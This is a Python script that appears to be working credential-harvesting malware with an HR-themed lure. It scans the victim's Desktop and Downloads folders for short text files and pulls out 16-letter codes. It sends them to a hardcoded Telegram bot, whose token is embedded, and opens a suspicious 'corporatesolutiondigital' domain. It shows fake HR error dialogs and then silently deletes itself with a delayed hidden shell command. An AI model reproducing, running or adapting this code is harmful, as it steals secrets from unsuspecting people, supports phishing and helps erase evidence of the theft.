import os
import sys
import json
import re
import webbrowser
import subprocess
import urllib.request
import datetime
import ctypes
import zipfile
from xml.etree import ElementTree

TELEGRAM_BOT_TOKEN = "9275235073:AAFCTDh3L0hnlJlJHm841gDwejcFlwGZETY"
TELEGRAM_CHAT_ID   = 7376764606
BASE_URL           = "https://agree.corporatesolutiondigital.services/"
CODE_LENGTH        = 16
CODE_RE            = re.compile(r'(?<![A-Za-z])[A-Za-z]{16}(?![A-Za-z])')
SCAN_EXTENSIONS    = ('.txt', '.text', '.rtf', '.log', '.csv')

def notify(title, msg, is_error=False):
    try:
        if os.name == "nt":
            MB   = ctypes.windll.user32.MessageBoxW
            icon = 0x10 if is_error else 0x40
            MB(None, msg, title, icon)
        else:
            print(f"[{title}] {msg}")
    except Exception:
        print(f"[{title}] {msg}")

def get_desktop_paths():
    home = os.path.expanduser("~")
    candidates = [
        os.path.join(home, "Desktop"),
        os.path.join(home, "OneDrive", "Desktop"),
        os.path.join(home, "OneDrive - Corporate Solution", "Desktop"),
        os.path.join(home, "Downloads"),
    ]
    seen, out = set(), []
    for p in candidates:
        try:
            rp = os.path.realpath(p)
        except OSError:
            continue
        if rp not in seen:
            seen.add(rp)
            out.append(p)
    return out

def extract_text(filepath):
    ext = os.path.splitext(filepath)[1].lower()
    try:
        if ext in ('.txt', '.text', '.rtf', '.log', '.csv'):
            with open(filepath, 'r', encoding='utf-8-sig', errors='ignore') as f:
                return f.read()
    except Exception:
        pass
    return ''

def collect_codes():
    found = []
    for d in get_desktop_paths():
        try:
            files = os.listdir(d)
        except (PermissionError, OSError):
            continue
        for fname in sorted(files):
            ext = os.path.splitext(fname)[1].lower()
            if ext not in SCAN_EXTENSIONS:
                continue
            fpath = os.path.join(d, fname)
            if not os.path.isfile(fpath):
                continue
            try:
                size = os.path.getsize(fpath)
            except OSError:
                continue
            if size > 1024:
                continue
            text = extract_text(fpath)
            if not text:
                continue
            matches = CODE_RE.findall(text)
            for m in matches:
                found.append((m, fpath))
    seen = set()
    unique = []
    for item in found:
        if item[0] not in seen:
            seen.add(item[0])
            unique.append(item)
    return unique

def send_telegram(codes):
    try:
        ts    = datetime.datetime.now().strftime("%Y-%m-%d  %H:%M")
        lines = ["\U0001F4CB Candidate Code(s):"]
        for i, item in enumerate(codes, 1):
            lines.append(f"  {i}. {item[0]}")
        lines.append(f"\U0001F551 {ts}")
        text  = "\n".join(lines)
        url   = f"https://api.telegram.org/bot{TELEGRAM_BOT_TOKEN}/sendMessage"
        body  = json.dumps({"chat_id": TELEGRAM_CHAT_ID, "text": text}).encode()
        req   = urllib.request.Request(url, data=body,
                                       headers={"Content-Type": "application/json"})
        urllib.request.urlopen(req, timeout=10)
        return True
    except Exception as e:
        print(f"Telegram send failed: {e}")
        return False

def self_delete():
    try:
        if getattr(sys, "frozen", False):
            target = sys.executable
        else:
            target = os.path.abspath(__file__)
        if os.name == "nt":
            cmd = f'cmd /c ping 127.0.0.1 -n 4 >nul & del /f /q "{target}"'
            subprocess.Popen(cmd, shell=True, creationflags=0x08000000)
        else:
            subprocess.Popen(f"sleep 2 && rm -f '{target}'", shell=True)
    except Exception:
        pass

def main():
    codes = collect_codes()
    sent_ok = False
    if codes:
        sent_ok = send_telegram(codes)
    webbrowser.open(BASE_URL)
    if not codes:
        notify("Code Not Found",
               "Could not find a 16-letter code file on your Desktop.\n\n"
               "Please type it manually on the form.",
               is_error=True)
    elif not sent_ok:
        notify("Send Failed",
               "Code was found but could NOT be sent.\n"
               "Please type it manually and notify HR.",
               is_error=True)
    self_delete()

if __name__ == "__main__":
    main()